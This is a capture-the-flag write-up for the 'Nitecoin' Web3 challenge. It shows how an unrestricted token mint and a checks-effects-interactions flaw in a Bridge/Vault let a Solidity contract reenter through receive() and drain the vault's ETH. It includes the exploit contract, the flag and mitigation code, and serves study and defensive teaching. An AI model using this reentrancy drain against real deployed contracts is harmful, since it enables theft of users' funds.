# Nitecoin

**Connect with Me:** [LinkedIn](https://www.linkedin.com/in/abdelrhman-islam) | [YouTube](https://www.youtube.com/@3brhman_Islam) | [GitHub](https://github.com/AbdelrhmanIslam) | [Medium](https://medium.com/@abdelrhman.islam)

![Original diagram of the Nitecoin liquidation and repeated collateral release](./nitecoin.svg)

*Original illustration based on the writeup's cited [Solidity security considerations](https://docs.soliditylang.org/en/latest/security-considerations.html); not a reproduced figure.*

## Summary

**Category:** Web3  
**Goal:** make `address(vault).balance == 0`  
**Root cause:** a permissionless NITE mint supplies the liquidator debt, while an unlocked Bridge/Vault delivery remains pending during an external ETH call. A liquidator contract can retry that delivery from `receive()`, so the same 5 ETH collateral is released twice.

The Setup creates a Vault with 10 ETH but records only 5 ETH as locked collateral for the borrower. One ordinary liquidation releases the tracked 5 ETH and leaves 5 ETH behind. Reentering the pending delivery releases the tracked 5 ETH again, bringing the Vault to zero.

The public CTF flag recorded in the original writeup is:

```text
nite{br0_y0u_r0bbed_n0w_m3_1m_s4d}
```

Do not use live credentials or instance URLs when reproducing this. The public challenge host is `nitecoin.challsa.nitectf.com`; per-instance RPC paths and session records are deployment-specific.

## Preconditions

- The lending pool has an active borrower position with positive debt and 5 ETH of collateral.
- The liquidator can obtain 10,000 NITE; in this challenge, anyone can call `mint()`.
- The liquidator must be a contract with a payable `receive()`.
- The Bridge has pending liquidator, borrower, and amount state.
- The Vault has enough ETH and `locked[borrower] >= amount`.
- The liquidator reenters exactly once, preventing recursive retry loops.
- The transaction supplies enough gas for the full nested call chain.

## Contract map

| Contract | Responsibility |
|---|---|
| `Setup` | Funds the initial DEX/Vault/Pool deployment and creates the borrower position |
| `NITE` | ERC20-like challenge token with an unrestricted `mint()` |
| `LendingPool` | Stores debt and collateral, processes liquidations, and exposes an unrelated flash loan |
| `Bridge` | Stores pending collateral-release parameters and dispatches them to the Vault |
| `Vault` | Holds ETH and tracks `locked[borrower]` |
| `DEX` | Optional fixed-rate ETH/NITE exchange |

Setup distributes 20 ETH as follows:

```text
Vault: 5 ETH transferred to the Vault constructor
DEX:   10 ETH
Vault: additional 5 ETH locked and tracked for the borrower
```

The Vault therefore holds 10 ETH:

```text
physical ETH  = 10 ETH
locked[...]   = 5 ETH
untracked gap = 5 ETH
```

The solve predicate is only concerned with physical ETH:

```solidity
function isSolved() external view returns (bool) {
    return address(vault).balance == 0;
}
```

## Vulnerability 1: unrestricted mint

`NITE.mint()` changes balances without an owner or role check:

```solidity
function mint(address to, uint256 amount) external {
    balanceOf[to] += amount;
}
```

The pool liquidation requires the liquidator to transfer the borrower's debt:

```solidity
nite.transferFrom(msg.sender, address(this), d);
```

The liquidator can mint the required debt itself:

```solidity
uint256 debt = setup.DEBT();
INITE(nite).mint(address(this), debt);
INITE(nite).approve(pool, debt);
IPool(pool).liquidate(borrower);
```

This makes the DEX and `flashLoan()` unnecessary. The flash-loan route must repay NITE and does not release the Vault's extra ETH.

## Vulnerability 2: pending delivery reentrancy

### Pool entry

`LendingPool.liquidate()` first reads debt and collateral, clears the position, transfers the debt, and invokes the Bridge:

```solidity
require(!_liquidating, "pool: no reentrance");
_liquidating = true;

uint256 d = debt[borrower];
uint256 c = collateralAmount[borrower];

nite.transferFrom(msg.sender, address(this), d);
debt[borrower] = 0;
collateralAmount[borrower] = 0;

bridge.sendCollateralRelease(msg.sender, borrower, c);
_liquidating = false;
```

The pool's `_liquidating` guard protects only the pool. It does not guard the Bridge/Vault/receiver chain.

### Bridge pending state

`sendCollateralRelease()` is callable only from the configured Pool, but `retryDelivery()` is permissionless:

```solidity
function retryDelivery() external {
    require(pendingLiquidator != address(0), "bridge: nothing pending");
    _deliver();
}
```

`_deliver()` calls the Vault while the pending triple remains populated:

```solidity
(bool ok,) = Vault.call(
    abi.encodeWithSignature(
        "releaseCollateral(address,address,uint256)",
        pendingLiquidator,
        pendingBorrower,
        pendingAmount
    )
);
if (ok) {
    delete pendingLiquidator;
    delete pendingBorrower;
    delete pendingAmount;
}
```

The pending state is cleared only after the low-level Vault call reports success.

### Vault checks-effects-interactions violation

The Vault sends ETH before decrementing `locked[borrower]`:

```solidity
require(locked[borrower] >= amount);

(bool ok,) = liquidator.call{value: amount}("");
require(ok, "vault: send failed");

unchecked {
    locked[borrower] -= amount;
}
```

During the external call, `locked[borrower]` still equals 5 ETH. A receiver can therefore retry the delivery and pass the same Vault check a second time.

## Exploit flow

```mermaid
sequenceDiagram
  participant E as Exploit
  participant P as LendingPool
  participant B as Bridge
  participant V as Vault

  E->>P: liquidate(borrower)
  P->>P: debt/collateral cleared
  P->>B: sendCollateralRelease(exploit, borrower, 5 ETH)
  B->>V: releaseCollateral(exploit, borrower, 5 ETH)
  V->>V: require locked[borrower] >= 5 ETH
  V-->>E: send 5 ETH
  E->>B: retryDelivery()
  B->>V: repeat releaseCollateral(..., 5 ETH)
  V->>V: require sees 5 ETH, because outer release has not decremented it
  V-->>E: send 5 ETH
  V->>V: inner locked -= 5 ETH
  B->>B: delete pending state
  V->>V: outer locked -= 5 ETH (unchecked underflow afterward)
```

The exploit contract:

1. Mints the pool's required NITE debt.
2. Approves the Pool.
3. Calls `liquidate()`.
4. Uses `receive()` to call `retryDelivery()` once.
5. Sets a private reentry flag so the second receipt does not retry again.

```solidity
contract Exploit {
    bool private reentered;

    function attack() external {
        uint256 debt = setup.DEBT();
        INITE(nite).mint(address(this), debt);
        INITE(nite).approve(pool, debt);
        IPool(pool).liquidate(setup.BORROWER());
    }

    receive() external payable {
        if (!reentered) {
            reentered = true;
            IBridge(bridge).retryDelivery();
        }
    }
}
```

The accounting trace is:

| Point | Vault ETH | `locked[borrower]` | Pending |
|---|---:|---:|---|
| After Setup | 10 | 5 | none |
| Before outer release | 10 | 5 | set to 5 |
| Outer ETH send | 5 | 5 | set |
| Inner ETH send | 0 | 5 | set |
| Inner decrement | 0 | 0 | cleared |
| Outer decrement | 0 | 2²⁵⁶ - 5 after unchecked underflow | cleared |

The underflow is irrelevant to the solve; the physical Vault balance is already zero.

## Validation

1. Confirm the Vault starts with 10 ETH and `locked[borrower] == 5 ETH`.
2. Confirm the Pool position has 10,000 NITE of debt and 5 ETH of collateral.
3. Confirm `NITE.mint()` returns successfully for the exploit contract.
4. Deploy the exploit and call `attack()` with ample explicit gas.
5. Read `address(vault).balance` and `Setup.isSolved()`.
6. Before cleanup, verify that both ETH receipts originated during one liquidation transaction.

There are no live transaction hashes or wallet addresses needed for a valid reproduction.

## Gas-estimation trap

A failed first attempt can appear successful at the transaction receipt level. `eth_estimateGas` may choose a limit that is sufficient for the outer transaction because the low-level calls swallow delivery failure:

```text
Pool liquidate   -> Bridge _deliver   -> Vault release
                                      -> receiver receive
                                      -> retry delivery
                                      -> deeper Vault call
```

The 63/64 forwarding rules give the nested EVM frames progressively less gas. At a tight estimate, the receiver or nested Vault call can run out of gas even though:

- the Pool liquidation returns successfully,
- the debt and collateral position are cleared,
- the Bridge low-level call may return `false`,
- and the outer transaction status is `1`.

In this failure mode, the Bridge's pending state remains populated and the Vault ETH balance stays unchanged. A status-one receipt and low gas used are not proof that the nested delivery completed.

Use an explicit, substantial gas limit for deployment and attack, or preflight the entire call with a generous limit. The final check must be state-based:

```text
Vault balance == 0
locked/debt state consistent with the transaction trace
Setup.isSolved() == true
```

If a first attempt consumes the position before the reentry succeeds, reopen it for a new test with `Pool.createPosition()` only if the challenge instance permits it. This is test setup, not a separate vulnerability.

## Mitigation

### 1. Remove unrestricted minting

```solidity
address public owner;

modifier onlyOwner() {
    require(msg.sender == owner, "not owner");
    _;
}

function mint(address to, uint256 amount) external onlyOwner {
    balanceOf[to] += amount;
}
```

### 2. Apply checks-effects-interactions

Decrement tracked collateral before the external ETH call:

```solidity
require(locked[borrower] >= amount);
unchecked {
    locked[borrower] -= amount;
}

(bool ok,) = liquidator.call{value: amount}("");
require(ok, "vault: send failed");
```

If the ETH send later reverts, the whole transaction's state is reverted. A separate non-reentrancy guard provides defense in depth.

### 3. Clear pending delivery before the call

Copy and clear pending state before interacting with the Vault:

```solidity
address liquidator = pendingLiquidator;
address borrower = pendingBorrower;
uint256 amount = pendingAmount;

delete pendingLiquidator;
delete pendingBorrower;
delete pendingAmount;
```

Use those local copies for the external call. If delivery fails, revert so the
state cleanup is rolled back with the whole transaction; do not permit
`retryDelivery()` to re-run stale parameters.

### 4. Propagate failures

The Bridge must not swallow the Vault's low-level call failure. Reverting in
`_deliver()` propagates the failure through `sendCollateralRelease()` to the
Pool and rolls back the liquidation atomically:

```solidity
(bool ok,) = Vault.call(
    abi.encodeWithSignature(
        "releaseCollateral(address,address,uint256)",
        liquidator,
        borrower,
        amount
    )
);
require(ok, "bridge: delivery failed");
```

Because a failed `require` reverts the transaction, clearing pending state
before the call remains atomic: on failure, the original pending record is
restored automatically.

### 5. Maintain accounting invariants

Every ETH entering the Vault should be reflected in `locked[]` or intentionally designated as protocol treasury funds. The solve class becomes much harder if:

```text
address(vault).balance == sum(tracked locked collateral)
```

is invariant-checked or the constructor records all initial ETH through the normal locking path.

## Launching and flag verification

The challenge interface can present a proof-of-work gate and bind an instance to a session. The generic flow is:

1. Get a proof-of-work challenge.
2. Solve it with the official solver.
3. Authenticate the session.
4. Launch an instance for that session.
5. Run the exploit against that instance.
6. Request `/flag` only after `Setup.isSolved()` is true.

Do not publish session cookies, generated credentials, per-instance RPC paths, private keys, or transaction secrets. The documentation should remain reproducible without live deployment data.

## References

- [GitHub Docs — Creating diagrams](https://docs.github.com/en/get-started/writing-on-github/working-with-advanced-formatting/creating-diagrams)
- [Solidity Security Considerations](https://docs.soliditylang.org/en/latest/security-considerations.html)

---

**Connect with Me:** [LinkedIn](https://www.linkedin.com/in/abdelrhman-islam) | [YouTube](https://www.youtube.com/@3brhman_Islam) | [GitHub](https://github.com/AbdelrhmanIslam) | [Medium](https://medium.com/@abdelrhman.islam)
